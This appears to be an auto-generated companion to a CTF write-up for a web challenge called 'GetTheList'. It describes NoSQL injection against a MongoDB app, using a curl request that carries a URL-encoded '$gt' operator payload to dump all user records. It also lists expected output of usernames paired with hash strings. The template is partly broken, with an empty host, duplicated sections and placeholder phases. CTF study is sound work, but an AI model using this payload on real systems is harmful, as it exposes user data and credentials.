# 200 GetTheList

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-30344F0EE40CAC7B`
> Repository: jesusgavancho/CTF-Challenges
> Original path: WebHacking/200-GetTheList/SOLUTION.md
> Source: https://github.com/jesusgavancho/CTF-Challenges/blob/9fb708d1b7a64ebc8309e3559b80d96915c6ada6/WebHacking/200-GetTheList/SOLUTION.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Challenges
**Difficulty:** 

## Description

Solution ======== To solve the problem you need to find out that it is vulnerable to NoSQL injection, since the application is using a MongoDB. To solve the problem you need to retrieve all data from the users in the database. The list: Flag 1195254

## Concept

Solution ======== To solve the problem you need to find out that it is vulnerable to NoSQL injection, since the application is using a MongoDB. To solve the problem you need to retrieve all data from the users in the database. The list: Flag 1195254

## Objective

Reproduce the documented solution for 200 GetTheList and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl 'http:///user/%7B%22$gt%22:%20%22%22%7D' -H 'Host: '
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** sgaivota_7148e4934addcddf2cbfe5460f80dee8b87762bfbb45f38c79a2385f398b6052,8e6b3890f99e5153fc786f4a32d3b3c00bc5d5c1432ff9ffcb22d3ecc5e1f687
bruce_0f0c13b699793c02382b2767f9de3234a0fd4a9cd6853757d6a2a86a2b46e4a3,56c7fd904eb97e9834ca476a5636335ab1a9ae6b48ffc433e3a1682679c37d58
chuck_3079ed4ab72f4c4eb3702eab8ac463af21e54ce49cce5bbf9909f3a71a58e6c0,75d8c434c2537748f01aa4e86e7c379ac71e261bbb890666750fdb7a8184f4c0

## Source

- Repository: `jesusgavancho/CTF-Challenges`
- Path: `WebHacking/200-GetTheList/SOLUTION.md`
- Commit: `9fb708d1b7a64ebc8309e3559b80d96915c6ada6`
- URL: https://github.com/jesusgavancho/CTF-Challenges/blob/9fb708d1b7a64ebc8309e3559b80d96915c6ada6/WebHacking/200-GetTheList/SOLUTION.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
